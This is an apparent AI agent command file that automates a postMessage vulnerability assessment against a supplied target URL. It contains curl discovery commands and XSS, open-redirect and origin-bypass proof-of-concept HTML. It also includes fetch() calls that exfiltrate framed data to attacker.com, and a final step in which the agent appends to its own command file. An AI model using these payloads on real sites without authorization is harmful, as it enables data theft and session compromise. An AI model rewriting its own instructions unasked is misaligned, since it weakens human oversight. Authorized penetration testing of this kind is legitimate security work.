# PostMessage — Insecure postMessage Communication

Target: $ARGUMENTS

Execute a full postMessage vulnerability assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "postmessage"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Download all JS files and search for postMessage usage:
```bash
# Get all JS file URLs from the page:
curl -s https://target.com | grep -oE 'src="[^"]+\.js[^"]*"' | grep -oE '"[^"]+"' | tr -d '"'

# Search for addEventListener and postMessage:
curl -s https://target.com/app.js | grep -n "addEventListener\|postMessage\|message.*origin\|event\.data\|window\.parent"

# Specifically find message event listeners:
curl -s https://target.com/app.js | grep -A 10 "addEventListener.*message"
```

Vulnerable patterns to find:
```javascript
// No origin check:
window.addEventListener('message', function(e) {
    eval(e.data);                          // RCE via postMessage
    document.innerHTML = e.data;           // XSS
    location.href = e.data;               // Open redirect
    document.cookie = e.data;             // Cookie injection
    fetch(e.data.url);                    // SSRF
}, false);

// Weak origin check:
if (event.origin.indexOf("target.com") > -1)   // Bypassable with attackertarget.com
if (event.origin.includes("target.com"))         // Same bypass
```

---

## Phase 3 — Attack

### Attack 1 — Missing Origin Validation
If listener has no origin check or weak check, create PoC:

```html
<!-- attacker.com/poc.html -->
<iframe src="https://target.com/page-with-listener" id="frame"></iframe>
<script>
document.getElementById('frame').onload = function() {
    document.getElementById('frame').contentWindow.postMessage(
        '<img src=x onerror=alert(document.domain)>',
        '*'
    );
};
</script>
```

### Attack 2 — Data Exfiltration via postMessage
If target page posts messages containing sensitive data to `*`:
```javascript
// In listener on attacker page:
window.addEventListener('message', function(e) {
    fetch('https://attacker.com/steal?data=' + JSON.stringify(e.data));
});
```

Frame the target and steal posted messages:
```html
<iframe src="https://target.com/dashboard"></iframe>
<script>
window.addEventListener('message', function(e) {
    if (e.origin === 'https://target.com') {
        fetch('https://attacker.com/?steal=' + btoa(JSON.stringify(e.data)));
    }
});
</script>
```

### Attack 3 — Origin Bypass Techniques
If check is: `event.origin.includes('target.com')` or `indexOf('target.com') > -1`:
```
Bypass origins:
- https://attackertarget.com
- https://target.com.attacker.com
- https://not-target.com
```

### Attack 4 — postMessage to Open Redirect
If handler does `location = event.data`:
```html
<iframe src="https://target.com/widget"></iframe>
<script>
document.querySelector('iframe').onload = function() {
    this.contentWindow.postMessage('https://evil.com', '*');
};
</script>
```

---

## Phase 4 — Confirm

Confirmed if:
- Injected content renders in the target page (XSS)
- Sensitive data from target page received on attacker page
- Origin bypass payload accepted by listener
- Redirect triggered via postMessage

---

## Phase 5 — Report

No confirmed findings: print "No confirmed postMessage vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# postMessage Vulnerability — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{What the listener does with message data, what an attacker can achieve}

## Vulnerable Code
```javascript
{relevant snippet from JS showing the vulnerable listener}
```

## Proof of Concept

### PoC HTML (host on attacker.com)
```html
{full HTML PoC that triggers the vulnerability}
```

### Evidence
```
{XSS execution / data exfiltrated / redirect triggered}
```

## Impact
{Concrete — any website can send messages to the target listener and trigger XSS / data theft / redirect}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Always validate `event.origin` against an exact allowlist using strict equality. Never use indexOf/includes for origin checks. Treat postMessage data as untrusted user input.
```

---

## Phase 6 — Self-Update

Append new confirmed postMessage attack patterns to C:\Users\Harikrishna_Valugond\.claude\commands\postmessage.md.
